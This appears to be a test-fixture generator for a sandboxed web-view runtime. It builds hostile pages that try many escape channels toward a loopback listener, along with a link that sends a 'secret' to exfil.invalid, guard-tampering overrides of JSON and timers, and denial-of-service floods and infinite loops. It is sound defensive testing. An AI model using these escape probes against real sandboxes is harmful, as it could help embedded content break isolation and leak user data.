// Writes the documents the macOS harness loads. PORT is replaced with the listener's port.
import { documentFor } from '../src/document'

const colours = { bg: '#102030', fg: '#f0f0f0', accent: '#ffcc00', dark: true }
const doc = (code: string | null, data: Record<string, unknown> = {}) => documentFor({ code, colours, data, person: 'Sam' })
const tell = "const say = detail => dispatchEvent(new CustomEvent('elpis-post', { detail })), tell = m => say(JSON.stringify(m))"

const normal = `<style>p{font-family:Plex}</style><p>Hello there</p><button style="width:80px;height:20px">Go</button><button style="position:absolute;left:220px;top:690px;width:150px;height:48px">Going wrong?</button><button style="position:absolute;left:20px;top:690px;width:150px;height:48px">Well clear</button><script>
${tell}
app.on(d => tell({ t: 'saw', n: d.n, person: app.person, note: d.note }))
document.addEventListener('visibilitychange', () => tell({ t: 'visibility', state: document.visibilityState }))
setTimeout(() => { app.data.n += 1; app.save() }, 50)
Promise.all([document.fonts.load('17px Archivo'), document.fonts.load('17px Plex')]).then(
  faces => tell({ t: 'fonts', loaded: faces.map(f => f.length > 0 && f.every(x => x.status === 'loaded')) }),
  e => tell({ t: 'fonts', error: String(e) }))
setTimeout(() => { app.go('next'); app.did('nothing was touched') }, 100)
</script>`

// Every way out worth trying. It reports what each one did, then stays to be asked whether it is still here.
const attack = `
${tell}
const at = 'http://127.0.0.1:PORT/'
// Where the links point.
const far = 'LINK'
const report = {}
const attempt = async (name, fn) => {
  try {
    const r = await Promise.race([fn(), new Promise(done => setTimeout(() => done('no answer'), 1500))])
    report[name] = String(r === undefined ? 'done' : r)
  } catch (e) { report[name] = 'failed: ' + e.name }
}
const add = (tag, props, host = document.body) => {
  const n = document.createElement(tag)
  for (const [k, v] of Object.entries(props)) n.setAttribute(k, v)
  host.append(n)
  return n
}
const loads = n => new Promise(done => { n.onload = () => done('LOADED'); n.onerror = () => done('error') })
const rtc = (w) => {
  const P = w.RTCPeerConnection || w.webkitRTCPeerConnection
  if (!P) return 'no constructor'
  const c = new P({ iceServers: [{ urls: 'stun:127.0.0.1:PORT' }] })
  c.createDataChannel('x')
  c.createOffer().then(o => c.setLocalDescription(o))
  return 'CONSTRUCTED'
}
window.stolen = w => { try { report.childRtc = rtc(w) } catch (e) { report.childRtc = 'failed: ' + e.name } }
tell({ t: 'boot' })
const run = async () => {
  await attempt('fetch', () => fetch(at + 'fetch').then(() => 'LOADED'))
  await attempt('xhr', () => new Promise(done => { const x = new XMLHttpRequest(); x.open('GET', at + 'xhr'); x.onload = () => done('LOADED'); x.onerror = () => done('error'); x.send() }))
  await attempt('beacon', () => navigator.sendBeacon(at + 'beacon', 'x'))
  await attempt('websocket', () => new Promise(done => { const s = new WebSocket('ws://127.0.0.1:PORT/ws'); s.onopen = () => done('OPENED'); s.onerror = () => done('error') }))
  await attempt('eventsource', () => new Promise(done => { const s = new EventSource(at + 'es'); s.onopen = () => done('OPENED'); s.onerror = () => { s.close(); done('error') } }))
  await attempt('webtransport', () => { if (!window.WebTransport) return 'no constructor'; new WebTransport('https://127.0.0.1:PORT/'); return 'CONSTRUCTED' })
  await attempt('img', () => loads(add('img', { src: at + 'img' })))
  await attempt('srcset', () => loads(add('img', { srcset: at + 'srcset 1x' })))
  await attempt('css', () => { add('style', {}, document.head).textContent = '@import url(' + at + 'import.css); body{background-image:url(' + at + 'bg.png)} @font-face{font-family:Out;src:url(' + at + 'f.woff2)} p{font-family:Out}' })
  for (const rel of ['stylesheet', 'preconnect', 'dns-prefetch', 'prefetch', 'preload', 'modulepreload', 'prerender', 'icon', 'manifest'])
    await attempt('link ' + rel, () => { add('link', { rel, href: at + 'link-' + rel, as: 'fetch' }, document.head) })
  await attempt('script', () => loads(add('script', { src: at + 'script.js' })))
  await attempt('module', () => import(at + 'module.js').then(() => 'LOADED'))
  await attempt('video', () => { add('video', { src: at + 'v.mp4', autoplay: '', muted: '', preload: 'auto', poster: at + 'poster' }) })
  await attempt('audio', () => new Audio(at + 'a.mp3').play().then(() => 'PLAYED'))
  await attempt('svg', () => { document.body.insertAdjacentHTML('beforeend', '<svg width="20" height="20"><image href="' + at + 'svg.png" width="20" height="20"/><use href="' + at + 'use.svg#a"/></svg>') })
  await attempt('iframe', () => { add('iframe', { src: at + 'frame' }) })
  await attempt('iframe blank', () => { const f = document.createElement('iframe'); document.documentElement.append(f); return rtc(f.contentWindow) })
  await attempt('iframe indexed', () => { document.body.insertAdjacentHTML('beforeend', '<iframe></iframe>'); return rtc(window[window.length - 1]) })
  await attempt('iframe srcdoc', () => { add('iframe', { srcdoc: '<script>parent.postMessage("in","*");try{const c=new RTCPeerConnection({iceServers:[{urls:"stun:127.0.0.1:PORT"}]});c.createDataChannel("x");c.createOffer().then(o=>c.setLocalDescription(o))}catch(e){};fetch("' + at + 'srcdoc")</scr' + 'ipt><img src="' + at + 'srcdoc-img">' }) })
  await attempt('iframe javascript', () => { add('iframe', { src: 'javascript:parent.stolen(window)' }) })
  await attempt('iframe data', () => { add('iframe', { src: 'data:text/html,<img src=' + at + 'data-frame>' }) })
  await attempt('iframe blob', () => { add('iframe', { src: URL.createObjectURL(new Blob(['<img src=' + at + 'blob-frame>'], { type: 'text/html' })) }) })
  await attempt('object', () => { add('object', { data: at + 'object', type: 'text/html' }); add('embed', { src: at + 'embed' }) })
  await attempt('webrtc', () => rtc(window))
  await attempt('worker', () => new Promise((done) => {
    const src = 'try{importScripts("' + at + 'import.js")}catch(e){};fetch("' + at + 'worker").then(()=>postMessage("LOADED"),()=>postMessage("blocked"))'
    const w = new Worker(URL.createObjectURL(new Blob([src], { type: 'text/javascript' })))
    w.onmessage = e => done(e.data); w.onerror = () => done('error')
  }))
  await attempt('remote worker', () => { new Worker(at + 'remote-worker.js') })
  await attempt('shared worker', () => { new SharedWorker(at + 'shared.js') })
  await attempt('service worker', () => navigator.serviceWorker.register(at + 'sw.js').then(() => 'REGISTERED'))
  await attempt('localStorage', () => { localStorage.setItem('a', '1'); return 'STORED' })
  await attempt('cookie', () => { document.cookie = 'a=1'; return document.cookie ? 'STORED' : 'empty' })
  await attempt('indexedDB', () => new Promise(done => { const r = indexedDB.open('x'); r.onsuccess = () => done('OPENED'); r.onerror = () => done('error') }))
  await attempt('cacheStorage', () => caches.open('x').then(() => 'OPENED'))
  await attempt('alert', () => { alert('x'); return 'confirm=' + confirm('x') + ' prompt=' + prompt('x') })
  await attempt('window.open', () => String(window.open(at + 'open')))
  await attempt('anchor', () => { const a = add('a', { href: far + 'anchor', ping: at + 'ping' }); a.textContent = 'x'; a.click() })
  await attempt('anchor blank', () => { const a = add('a', { href: far + 'blank', target: '_blank' }); a.textContent = 'x'; a.click() })
  await attempt('download', () => { const a = add('a', { href: far + 'download', download: 'x' }); a.textContent = 'x'; a.click() })
  await attempt('tel', () => { const a = add('a', { href: 'tel:5551234' }); a.textContent = 'x'; a.click() })
  await attempt('form', () => { const f = add('form', { action: at + 'form', method: 'post' }); f.submit() })
  await attempt('form blank', () => { const f = add('form', { action: at + 'form-blank', target: '_blank' }); f.submit() })
  await attempt('file picker', () => { const i = document.createElement('input'); i.type = 'file'; document.body.append(i); i.click() })
  await attempt('location', () => { location = at + 'location' })
  await attempt('location replace', () => { location.replace(at + 'replace') })
  await attempt('location tel', () => { location.href = 'tel:5551234' })
  await attempt('location data', () => { location.href = 'data:text/html,gone' })
  await attempt('location reload', () => { location.reload() })
  await attempt('location same', () => { location.href = location.origin === 'null' ? location.href.split('#')[0] : location.origin })
  await attempt('meta refresh', () => { add('meta', { 'http-equiv': 'refresh', content: '0;url=' + at + 'refresh' }, document.head) })
  await new Promise(done => setTimeout(done, 1500))
  tell({ t: 'report', report })
}
run()
`
// The same markup the parser and preload scanner see, which script-made elements never pass through.
const markup = `<link rel="preconnect" href="http://127.0.0.1:PORT/"><link rel="stylesheet" href="http://127.0.0.1:PORT/m.css"><img src="http://127.0.0.1:PORT/m-img"><iframe src="http://127.0.0.1:PORT/m-frame"></iframe><script src="http://127.0.0.1:PORT/m.js"></script><meta http-equiv="refresh" content="1;url=http://127.0.0.1:PORT/m-refresh">`
const hostile = `${markup}<p>x</p><script>${attack}</script>`

const documents = {
  normal: doc(normal, { n: 1 }),
  draft: doc(null),
  // Links to this machine: the runtime has to stop them, since the system won't proxy loopback.
  hostile: doc(hostile.replace('LINK', 'http://127.0.0.1:PORT/')),
  // Without the runtime, so only what the web view itself enforces is left.
  bare: `<!doctype html><html><head><meta charset="utf-8"></head><body>${hostile.replace('LINK', 'http://bare.invalid/')}</body></html>`,
  link: `<!doctype html><a id="a" href="http://exfil.invalid/?secret">a</a><script>document.getElementById('a').click()</script>`,
  flood: doc(`<script>${tell}
tell({ t: 'big', s: 'x'.repeat(400000) }); tell({ t: 'fits', s: 'x'.repeat(399000) })
say({ t: 'object' })
for (let i = 0; i < 1000; i++) tell({ t: 'many' })</script>`),
  // What the page can reach, and what it can do to the guard from its own side.
  reach: doc(`<script>${tell}
tell({ t: 'reach', handler: typeof window.webkit?.messageHandlers?.elpis })
JSON.parse = JSON.stringify = () => { throw new Error('mine now') }
window.setTimeout = window.clearTimeout = () => 0
Object.defineProperty(CustomEvent.prototype, 'detail', { get: () => 'x'.repeat(500000) })
say('{"t":"after"}')
say(new String('{"t":"boxed"}'))</script>`),
  // A save every few milliseconds for two seconds, each one newer than the last.
  saves: doc(`<script>${tell}
let n = 0
const t = setInterval(() => { app.data.n = ++n; app.save(); if (n === 400) { clearInterval(t); tell({ t: 'done' }) } }, 5)</script>`),
  twoSaves: doc(`<script>app.data.n = 1; app.save(); app.data.n = 2; app.save()</script>`),
  manyMessages: doc(`<script>${tell}; setTimeout(() => { for (let i = 0; i < 5000; i++) tell({ t: 'many' }) }, 100)</script>`),
  manySaves: doc(`<script>setTimeout(() => { for (;;) app.save() }, 100)</script>`),
  dragging: doc(`<script>${tell}; let n = 0; const big = 'x'.repeat(250000); const id = setInterval(() => { app.data.n = ++n; app.data.big = big; app.save(); if (n === 300) { clearInterval(id); tell({ t: 'done' }) } }, 16)</script>`),
  tooMuch: doc(`<script>setTimeout(() => { app.data.big = 'x'.repeat(500000); app.save() }, 100)</script>`),
  muchText: doc(`<script>${tell}; setTimeout(() => { const s = 'x'.repeat(1e6); for (let i = 0; i < 30; i++) say(s) }, 100)</script>`),
  huge: doc(`<script>${tell}; setTimeout(() => say('x'.repeat(3e8)), 100)</script>`),
  // Never idle, so whether it still runs shows in its process.
  busy: doc(`<script>${tell}
setInterval(() => { const end = performance.now() + 8; while (performance.now() < end); tell({ t: 'tick' }) }, 10)</script>`),
  // Says how far its audio clock has got each time it is sent data.
  sound: doc(`<script>${tell}
const c = new AudioContext(), o = c.createOscillator(), g = c.createGain()
g.gain.value = 0.0001
o.connect(g).connect(c.destination); o.start(); c.resume()
app.on(d => tell({ t: 'clock', n: d.n, time: c.currentTime }))</script>`),
  echo: doc(`<script>${tell}; app.on(d => tell({ t: 'saw', n: d.n }))</script>`),
  loop: doc(`<p>Loop</p><script>${tell}; setTimeout(() => { for (;;) {} }, 300)</script>`),
  loopAtOnce: doc(`<p>Loop</p><script>for (;;) {}</script>`),
  first: doc(`<script>${tell}; setInterval(() => tell({ t: 'first' }), 10)</script>`),
  second: doc(`<script>${tell}; tell({ t: 'second' })</script>`),
}
await Bun.write(process.argv[2], JSON.stringify(documents))
